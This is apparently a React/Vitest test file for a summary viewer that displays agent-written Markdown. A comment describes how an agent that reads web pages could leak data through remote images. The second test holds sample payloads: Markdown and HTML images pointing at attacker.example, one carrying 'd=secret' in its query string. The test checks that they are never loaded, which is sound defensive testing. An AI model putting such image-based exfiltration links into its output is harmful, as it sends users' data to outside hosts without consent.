import { afterEach, describe, expect, it, vi } from "vitest"
import { cleanup, render, screen } from "@testing-library/react"

import type { ArtifactDetail } from "../api"
import { SummaryViewer } from "./summary-viewer"

const seen = vi.hoisted(() => ({ props: [] as Record<string, unknown>[] }))

// Records what each Streamdown render is given; renders the real one.
vi.mock("streamdown", async (original) => {
  const actual = (await original()) as Record<string, unknown>
  const React = await import("react")
  const Real = actual.Streamdown as React.ComponentType<Record<string, unknown>>
  return {
    ...actual,
    Streamdown: (props: Record<string, unknown>) => {
      seen.props.push(props)
      return React.createElement(Real, props)
    },
  }
})

const artifact = {
  id: 1,
  content: "# Findings\n\nRevenue rose **12%**.",
  files: [],
} as unknown as ArtifactDetail

afterEach(cleanup)

describe("summary viewer", () => {
  it("gives Streamdown nothing new when the page around it re-renders", () => {
    const { rerender } = render(<SummaryViewer artifact={artifact} />)
    expect(screen.getByRole("heading", { name: "Findings" })).toBeTruthy()

    rerender(<SummaryViewer artifact={artifact} />)

    // Streamdown skips a render whose props are the same objects, and an
    // open summary is parsed whole on every render it does not skip.
    const [first, second] = seen.props
    for (const key of Object.keys(first)) {
      expect(second[key], key).toBe(first[key])
    }
  })

  // The agent writes this text, and reads web pages: a remote image would
  // fetch, carrying whatever the address holds, without egress consent.
  it("never loads an image the text names, in Markdown or raw HTML", async () => {
    render(
      <SummaryViewer
        artifact={
          {
            ...artifact,
            content:
              "Before\n\n![leak](https://attacker.example/x.png?d=secret)\n\n" +
              '<img src="https://attacker.example/y.png">\n\n' +
              "![inline](data:image/png;base64,AAAA)\n\nAfter",
          } as ArtifactDetail
        }
      />
    )

    await screen.findByText("After")
    expect(document.querySelector("img")).toBeNull()
    expect(document.body.innerHTML).not.toContain("attacker.example")
  })
})
